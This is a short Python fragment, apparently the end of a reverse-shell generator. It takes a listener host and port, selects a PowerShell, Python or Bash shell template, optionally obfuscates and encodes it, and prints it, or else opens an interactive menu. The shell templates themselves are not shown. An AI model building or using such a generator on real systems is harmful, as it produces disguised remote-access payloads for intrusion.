        args = parser.parse_args()

        if args.payload == "powershell":
            lang = "powershell"
        elif args.payload == "python":
            lang = "python"
        else:
            lang = "bash"
        
        shell = shell_map[args.payload](args.lhost, args.lport)
        if args.obfuscate:
            shell = obfuscate_shell(shell, lang)
        shell = encode_shell(shell, args.encode, lang)
        
        print(shell)
    else:
        # Run in interactive mode if no arguments are given
        display_info()
        interactive_menu()

if __name__ == "__main__":
    main()